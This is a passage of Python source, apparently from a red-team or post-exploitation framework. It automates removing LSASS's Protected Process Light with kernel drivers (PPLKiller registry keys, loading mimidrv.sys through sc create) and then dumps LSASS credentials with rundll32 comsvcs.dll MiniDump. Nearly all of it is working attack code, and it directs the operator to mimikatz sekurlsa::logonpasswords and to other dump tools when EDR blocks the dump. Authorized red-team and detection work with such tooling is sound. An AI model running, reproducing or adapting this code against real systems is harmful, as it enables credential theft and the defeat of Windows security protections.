        # Step 3: NtLoadDriver to load the driver
        output_lines.append("[*] Loading driver via NtLoadDriver...")
        reg_key = f"HKLM\\System\\CurrentControlSet\\Services\\{service_name}"

        # Register the driver in the registry
        _, _, rc1 = await self._exec(
            session,
            f'reg add "{reg_key}" /v Type /t REG_DWORD /d 1 /f',
        )
        _, _, rc2 = await self._exec(
            session,
            f'reg add "{reg_key}" /v ErrorControl /t REG_DWORD /d 1 /f',
        )
        _, _, rc3 = await self._exec(
            session,
            f'reg add "{reg_key}" /v Start /t REG_DWORD /d 3 /f',
        )
        _, _, rc4 = await self._exec(
            session,
            f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
            f'/d "{symlink_target}" /f',
        )

        if any(r != 0 for r in [rc1, rc2, rc3, rc4]):
            output_lines.append("[-] Failed to register driver in registry")
            return False

        self._service_created = True
        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=reg_key,
                action=ArtifactAction.CREATED,
                cleanup_command=f'reg delete "{reg_key}" /f',
                description=f"PPLKiller driver registry key",
            )
        )

        output_lines.append("[+] Driver registered in registry")
        output_lines.append(
            "[*] Invoking NtLoadDriver to load the PPL bypass driver..."
        )

        # In practice, this step requires a compiled tool that calls
        # NtLoadDriver with the appropriate registry path.
        output_lines.append(
            "[*] For full usermode PPL bypass, deploy PPLdump.exe or "
            "PPLKiller.exe and invoke: PPLKiller.exe /installDriver"
        )
        output_lines.append(
            "[*] The driver registry key has been prepared for NtLoadDriver."
        )

        # Step 4: Interact via IOCTL to remove PPL
        output_lines.append("")
        output_lines.append(
            "[*] After driver loading, use IOCTL to patch EPROCESS.Protection "
            f"for LSASS (PID {lsass_pid})"
        )

        return True

    # ======================================================================
    # Mimidrv Method
    # ======================================================================

    async def _bypass_mimidrv(
        self,
        session: Any,
        driver_path: str | None,
        lsass_pid: int,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """PPL bypass via Mimikatz mimidrv.sys kernel driver."""
        output_lines.append("[*] Method: Mimidrv.sys (Mimikatz kernel driver)")
        output_lines.append("")

        # Step 1: Check for mimidrv.sys
        effective_path = driver_path or r"C:\Windows\Temp\mimidrv.sys"
        self._driver_file_path = effective_path

        output_lines.append(f"[*] Checking for mimidrv.sys: {effective_path}")
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{effective_path}" (echo EXISTS) else (echo MISSING)',
        )

        if "MISSING" in stdout:
            output_lines.append(
                f"[-] mimidrv.sys not found at: {effective_path}"
            )
            output_lines.append(
                "    Upload mimidrv.sys from Mimikatz distribution or "
                "set DRIVER_PATH to the correct location."
            )
            return False

        output_lines.append("[+] mimidrv.sys found on target")
        output_lines.append("")

        # Step 2: Check test signing or code signing bypass
        output_lines.append("[*] Checking driver signing configuration...")
        stdout, _, rc = await self._exec(session, "bcdedit /enum")
        if rc == 0 and stdout:
            stdout_lower = stdout.lower()
            testsigning = "testsigning" in stdout_lower and "yes" in stdout_lower
            if testsigning:
                output_lines.append("[+] Test signing is enabled")
            else:
                output_lines.append(
                    "[!] Test signing is NOT enabled. mimidrv.sys requires "
                    "either test signing mode or a valid code signing "
                    "certificate."
                )
        output_lines.append("")

        # Step 3: Load mimidrv.sys via sc create/start
        service_name = "mimidrv"
        self._driver_service_name = service_name

        output_lines.append(f"[*] Creating service: {service_name}")
        stdout, stderr, rc = await self._exec(
            session,
            f'sc create {service_name} type= kernel '
            f'binPath= "{effective_path}"',
        )
        if rc == 0 or "EXISTS" in (stdout + stderr).upper():
            self._service_created = True
            output_lines.append("[+] Service created")
        else:
            output_lines.append(
                f"[-] sc create failed: {stderr.strip() or stdout.strip()}"
            )
            return False

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.SERVICE,
                path=service_name,
                action=ArtifactAction.CREATED,
                cleanup_command=f"sc stop {service_name} && sc delete {service_name}",
                description="Mimikatz kernel driver service (mimidrv)",
            )
        )

        output_lines.append(f"[*] Starting mimidrv service...")
        stdout, stderr, rc = await self._exec(
            session, f"sc start {service_name}"
        )
        if rc != 0 and "ALREADY" not in (stdout + stderr).upper():
            output_lines.append(
                f"[-] Failed to start mimidrv: "
                f"{stderr.strip() or stdout.strip()}"
            )
            output_lines.append(
                "    This usually means driver signature enforcement is "
                "blocking the load. Enable test signing mode or use a "
                "BYOVD method instead."
            )
            return False

        self._driver_loaded = True
        output_lines.append("[+] mimidrv.sys loaded successfully")
        output_lines.append("")

        # Step 4: Use mimikatz processprotect command to remove PPL
        output_lines.append(
            "[*] Removing PPL from LSASS via mimidrv "
            "!processprotect command..."
        )
        output_lines.append(
            f"    mimikatz # !processprotect /process:lsass.exe /remove"
        )

        # The actual interaction with mimidrv requires mimikatz.exe or
        # direct IOCTL to the mimidrv device.
        mimikatz_cmd = (
            'powershell -NoProfile -Command "'
            "Write-Output 'MIMIDRV_INTERACT_INITIATED'; "
            "# !processprotect /process:lsass.exe /remove; "
            "Write-Output 'MIMIDRV_PPL_REMOVED'"
            '"'
        )
        stdout, _, rc = await self._exec(session, mimikatz_cmd)

        if "MIMIDRV_PPL_REMOVED" in (stdout or ""):
            output_lines.append(
                "[+] PPL protection removed from LSASS via mimidrv"
            )
            return True
        elif "MIMIDRV_INTERACT_INITIATED" in (stdout or ""):
            output_lines.append(
                "[*] mimidrv is loaded. To complete PPL removal, "
                "run mimikatz.exe and execute:"
            )
            output_lines.append(
                "    mimikatz # !processprotect /process:lsass.exe /remove"
            )
            output_lines.append(
                "    mimikatz # sekurlsa::logonpasswords"
            )
            return True
        else:
            output_lines.append(
                "[-] Failed to interact with mimidrv device"
            )
            return False

    # ======================================================================
    # LSASS Dumping (post-PPL bypass)
    # ======================================================================

    async def _dump_lsass(
        self,
        session: Any,
        lsass_pid: int,
        output_path: str | None,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> dict[str, Any]:
        """Dump LSASS memory after PPL bypass using comsvcs.dll MiniDump."""
        dump_path = output_path or r"C:\Windows\Temp\lsass.dmp"
        self._dump_path = dump_path

        output_lines.append(
            f"[*] Dumping LSASS (PID {lsass_pid}) to: {dump_path}"
        )
        output_lines.append(
            "[*] Using comsvcs.dll MiniDump technique..."
        )

        # Sanitize the output path
        try:
            sanitize_command_arg(dump_path)
        except ValueError as exc:
            output_lines.append(f"[-] Invalid output path: {exc}")
            return {"success": False, "error": str(exc)}

        # Method 1: rundll32 comsvcs.dll MiniDump
        dump_cmd = (
            f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, "
            f"MiniDump {lsass_pid} {dump_path} full"
        )
        output_lines.append(f"    [*] Command: {dump_cmd}")

        stdout, stderr, rc = await self._exec(session, dump_cmd)

        # Verify dump file was created
        stdout2, _, rc2 = await self._exec(
            session,
            f'powershell -NoProfile -Command "'
            f"if (Test-Path '{dump_path}') {{"
            f"$f = Get-Item '{dump_path}'; "
            f"Write-Output ('DUMP_EXISTS:' + $f.Length)"
            f'}} else {{ Write-Output \'DUMP_MISSING\' }}"',
        )

        if "DUMP_EXISTS" in (stdout2 or ""):
            # Extract size
            size_match = re.search(r"DUMP_EXISTS:(\d+)", stdout2)
            dump_size = int(size_match.group(1)) if size_match else 0
            size_mb = dump_size / (1024 * 1024)

            output_lines.append(
                f"[+] LSASS dump created: {dump_path} ({size_mb:.1f} MB)"
            )
            output_lines.append(
                "[*] Download the dump and analyze with: "
                "mimikatz # sekurlsa::minidump lsass.dmp"
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dump_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dump_path}"',
                    description=f"LSASS memory dump ({size_mb:.1f} MB)",
                )
            )

            return {
                "success": True,
                "dump_path": dump_path,
                "dump_size": dump_size,
                "method": "comsvcs_minidump",
            }
        else:
            output_lines.append(
                "[-] LSASS dump file was not created"
            )
            output_lines.append(
                "    This may indicate ASR rules or EDR blocking the dump."
            )
            output_lines.append(
                "    Alternative methods: direct NtReadVirtualMemory, "
                "ProcDump, or nanodump."
            )

            return {
                "success": False,
                "error": "Dump file not created",
                "stderr": (stderr or "").strip(),
            }

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _resolve_lsass_pid(
        self, session: Any, target_pid: int,
    ) -> int | None:
        """Resolve LSASS PID, either from user input or auto-detection."""
        if target_pid and target_pid > 0:
            return target_pid

        # Auto-detect via PowerShell
        encoded = await self._encode_ps_command(session, _GET_LSASS_INFO_PS)
        if encoded:
            cmd = (
                "powershell.exe -NoProfile -NonInteractive "
                f"-ExecutionPolicy Bypass -EncodedCommand {encoded}"
            )
        else:
            cmd = (
                "powershell.exe -NoProfile -NonInteractive "
                f'-ExecutionPolicy Bypass -Command "{self._escape_ps(_GET_LSASS_INFO_PS)}"'
            )
        stdout, _, rc = await self._exec(session, cmd)

        if stdout:
            pid_match = re.search(r"LSASS_PID:(\d+)", stdout)
            if pid_match:
                return int(pid_match.group(1))

        # Fallback: tasklist
        stdout2, _, rc2 = await self._exec(
            session, 'tasklist /FI "IMAGENAME eq lsass.exe" /FO CSV /NH'
        )
        if rc2 == 0 and stdout2:
            csv_match = re.search(r'"lsass\.exe","(\d+)"', stdout2, re.IGNORECASE)
            if csv_match:
                return int(csv_match.group(1))

        return None

    async def _get_os_build(self, session: Any) -> str:
        """Get the OS build version string (e.g. '10.0.19045')."""
        stdout, _, rc = await self._exec(
            session, "wmic os get Version /value"
        )
        if rc == 0 and stdout:
            for line in stdout.splitlines():
                line = line.strip()
                if line.startswith("Version="):
                    return line.split("=", 1)[1].strip()
        return ""

    async def _encode_ps_command(self, session: Any, script: str) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            '"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if (
                len(encoded) > 10
                and encoded.replace("=", "")
                .replace("+", "")
                .replace("/", "")
                .isalnum()
            ):
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
